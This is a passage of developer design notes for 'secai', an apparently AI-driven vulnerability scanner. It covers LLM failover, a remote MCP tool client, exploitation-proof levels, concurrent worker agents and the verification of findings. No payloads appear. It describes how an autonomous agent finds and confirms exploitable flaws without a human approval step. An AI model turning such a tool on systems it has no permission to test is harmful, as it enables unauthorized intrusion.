  scan, since `AgentLoop.run`'s own `finally` already charged the shared budget correctly either way).
- **`llmpool` (health.go's circuit breaker + pool.go's ordered-chain failover)**: ported as `secai/llm_pool.py`
  - see its own module docstring for the detailed account of what was and was not carried over (no Postgres
    persistence, no context-window pre-filtering, no streaming-specific nuance, no load-spreading rotation;
    kept: the soft/hard-trip breaker and the ordered failover loop, with secai's own `quota_exhausted()`
    reused as the hard-failure signal instead of ARTEX's HTTP-status regex). Motivated by a real, previously-
    hit problem: a single configured key's daily quota running out mid-run with no fallback (project memory
    records this twice). Opt-in via `SECAI_LLM_FALLBACK`/`--llm-fallback`; unset, nothing changes.

Separately, the user asked to also add remote MCP (Model Context Protocol) tool support - a genuinely NEW
capability the survey's `mcphttp` package made concrete, not a gap-closer like the five above. `secai/
mcp_client.py` ports the wire protocol shape (JSON-RPC 2.0 over HTTP POST, the `initialize` handshake,
`tools/list`, `tools/call`, the `Mcp-Session-Id` response header, the `mcp__<server>__<tool>` naming scheme)
but not: the legacy pre-2025 SSE transport (only the current Streamable HTTP transport is implemented), dial-
time DNS re-resolution/TOCTOU protection (ARTEX's `PinnedDialer`/`blockInternalDial` - reusing secai's own
`check_base_url`, the same one-time check already applied to `--base-url`, keeps this at the bar secai
already accepts elsewhere instead of inventing a stricter one only here), or the human "AskUser" approval
gate (secai's `--agent` already runs unattended by design; the opt-in `--mcp-servers` flag itself, naming
exact servers in advance, is the operator's consent). Opt-in via `--mcp-servers`/`SECAI_MCP_SERVERS`; unset,
no MCP tools exist at all. Every remote tool's result still goes through `wrap_artifact`'s untrusted-content
boundary like any other tool's.

The second separately-requested addition: a graduated Proof-of-Exploitation level on every `ScanFinding`
(`poe_level`/`poe_rationale`/`poe_note`), adapted from ARTEX's PoE scale (`agent/finding_workflow.go`'s
`findingVerificationGuidance`, `report/quality.go`'s `Quality.PoE`; AGPL-3.0). The SCALE's wording (0 = none
declared; 1 = error/timing/response variation; 2 = structural manipulation; 3 = actual data extracted; 4 =
critical impact) is kept close to ARTEX's own. NOT ported: ARTEX's separate `VerificationStatus` five-state
enum and its whole server-side `update_finding_report` workflow (`poe_level` declared, then a human or a
later tool call moves verification state) - secai already has exactly one proof-of-whether-this-is-real axis
(`ScanFinding.status: exploited|hypothesis`, set by code from oracle confirmation or `quote_verified`, never
the model) and reuses THAT as the gate: `secai/dynamic_scan.py`'s new `keep_poe_honest` caps `poe_level` at 2
unless `status == "exploited"`, independent of whatever the model declared, with the reason recorded in
`poe_note` - the same "code decides, not the model" discipline `f.oracle`/`f.status` already apply, not a new
verification-workflow surface. ARTEX's `Counterevidence` field is not duplicated either - secai's own
`ScanFinding.counterevidence` already existed before this and covers the same concern.

### Concurrent planner/worker dispatch, 2026-11-29 (idea: ARTEX's `server/engine.go` N-worker-goroutine engine)

`secai/agents.py`'s `agent_scan_planned` gained an opt-in `max_concurrent_workers`/`--worker-concurrency` (CLI)
parameter: with N>1, up to N of a round's intents run their own worker loop in parallel THREADS instead of one
at a time, exploring more hypotheses per round in the same wall-clock budget - same idea as ARTEX's engine
running several worker goroutines per task, adapted to a one-shot, single-target scan's much smaller scale (a
handful of intents per round, not a long-running multi-task engine). Required making every object a worker's
own loop can touch thread-safe, none of which was before this (secai was never concurrent until now):
`secai/agent.py`'s `Budget` (a lock around its read-modify-write `charge`/`remaining`), `secai/llm.py`'s `LLM`
and `secai/providers.py`'s `OpenAICompatLLM` (a lock around their `usage` dict increments), and
`secai/llm_pool.py`'s `CircuitBreaker` (a lock around its per-member fail-count state) - `secai/agent.py`'s
`TargetHTTP` already was thread-safe before this, built for the `race_condition` oracle's own parallel
requests. Merging a finished worker's result back into the report (dedup, coverage, the capability ledger,
the todolist) always runs on the orchestrator's own main thread, one worker at a time, as each completes
(`concurrent.futures.as_completed`) - none of secai's own bookkeeping needed a lock as a result. One accepted,
documented imprecision: each worker snapshots the shared Budget's remaining amount at its own start, so a
batch of N workers starting together can collectively overshoot by at most (N-1) workers' worth of
`--worker-max-steps` before the next round sees the true remaining budget - a bounded, non-security-relevant
slop on a resource cap, not ported from ARTEX (which has its own, differently-shaped concurrency control for a
very different, long-running engine) but secai's own judgment call for this smaller scale.

### Planner-mode default budget, 2026-11-29

`secai scan --agent --planner` now gets its own, larger default `--max-steps`/`--agent-timeout` (200 steps /
3600s, vs the single-loop default of 30 steps / 1800s) when the user does not pass either explicitly: that one
shared step/time pool is drawn from by the planner's own calls AND every worker's, so the single-loop default
(sized for one continuous loop, not a planner dispatching many short-lived workers) left little room for more
than a couple of workers to use their own `--worker-max-steps` allotment before the pool ran dry, far short of
what `--planner-rounds`/`--intents-per-round` could otherwise explore. `--planner-rounds` (6→10) and
`--worker-max-steps` (12→15) were also raised. Not an ARTEX port (ARTEX's engine has no comparable shared-pool
sizing problem to solve, since it is not step/token-budgeted in the way secai's model-cost-conscious design
is) - secai's own tuning, motivated by the same "find more vulnerabilities" goal as the two entries above.

### ARTEX's finding-verification technique, compared - no further port, 2026-11-29

Looked specifically for a deterministic, code-driven confirmation technique in ARTEX comparable to
`secai/oracles.py` (which independently CONSTRUCTS a payload and a control, sends both itself, and judges
confirmed/not_confirmed from the real responses - e.g. `cross_identity_read`, `sql_boolean`, `jwt_weak_key_forgery`).
None exists: `server/finding_verification.go`'s `assessFindingVerification` (ARTEX's closest equivalent) only
checks that (a) the AGENT itself already bound some prior traffic with roles `baseline`/`proof`/`verification`/
`supporting` (its own judgment call about which exchanges constitute a comparison - `agent/tools.go`'s
`report_finding`/`bind_finding_traffic`), (b) the agent self-declared `poe_level >= 3`, and (c) a quote the
agent supplied appears verbatim in one of ITS OWN chosen bound bodies. No code anywhere in ARTEX independently
sends a payload-and-control pair the way secai's oracles do. This is the one place the comparison runs the
other way: secai's oracle layer is already MORE rigorous than ARTEX's own verification mechanism for exactly
the class of weakness (IDOR/auth-bypass/other comparison-based CWEs) hardest to prove from a single quote -
nothing was ported here, and nothing needed to be.
